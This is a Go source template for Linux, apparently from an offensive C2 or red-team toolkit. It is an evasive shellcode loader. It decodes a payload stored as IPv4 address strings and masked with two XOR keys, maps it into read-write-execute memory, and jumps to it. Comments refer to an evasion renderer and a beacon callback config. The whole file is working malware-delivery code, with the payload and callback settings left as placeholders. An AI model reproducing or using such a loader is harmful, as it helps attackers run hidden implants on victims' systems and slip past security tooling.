//go:build linux

package main

import (
	"fmt"
	"syscall"
	"unsafe"
)

// _ipv4Data holds DoubleXOR-encoded PIC as IPv4 address strings (replaced at render time).
var _ipv4Data = []string{}

// _xorKey1 / _xorKey2 are random 32-byte XOR keys (replaced at render time).
var _xorKey1 = []byte{}
var _xorKey2 = []byte{}

// _padTail is the number of 0x90 padding bytes appended to the shellcode (replaced at render time).
var _padTail = 0

// _trailerJSON carries the beacon callback config (replaced at render time).
var _trailerJSON = []byte("__TRAILER_JSON__")

// decodeShellcode reverses the IPv4 → bytes → DoubleXOR encoding applied by renderEvasionLoader.
func decodeShellcode() []byte {
	var raw []byte
	for _, ip := range _ipv4Data {
		var a, b, c, d int
		if _, err := fmt.Sscanf(ip, "%d.%d.%d.%d", &a, &b, &c, &d); err != nil {
			continue
		}
		raw = append(raw, byte(a), byte(b), byte(c), byte(d))
	}
	if len(raw) == 0 {
		return nil
	}
	decoded := make([]byte, len(raw))
	for i := range raw {
		decoded[i] = raw[i] ^ _xorKey1[i%32] ^ _xorKey2[i%32]
	}
	if _padTail > 0 && _padTail < len(decoded) {
		decoded = decoded[:len(decoded)-_padTail]
	}
	return decoded
}

// main decodes the embedded shellcode, maps it executable, and transfers control.
func main() {
	pic := decodeShellcode()
	if len(pic) == 0 {
		return
	}
	// syscall.Mmap rather than SYS_MMAP: it hands back a []byte, so the copy needs
	// no conversion from a uintptr.
	mem, err := syscall.Mmap(-1, 0, len(pic),
		syscall.PROT_READ|syscall.PROT_WRITE|syscall.PROT_EXEC,
		syscall.MAP_ANON|syscall.MAP_PRIVATE)
	if err != nil {
		return
	}
	copy(mem, pic)

	// A Go func value is a pointer to a funcval whose first word is the code
	// address. Holding the mapping's base in an unsafe.Pointer and taking its
	// address therefore yields a funcval pointing at the shellcode, which is
	// what the call below jumps to. No uintptr is converted back to a pointer,
	// so vet's unsafeptr check stays satisfied.
	addr := unsafe.Pointer(&mem[0])
	fn := *(*func())(unsafe.Pointer(&addr))
	fn()
}
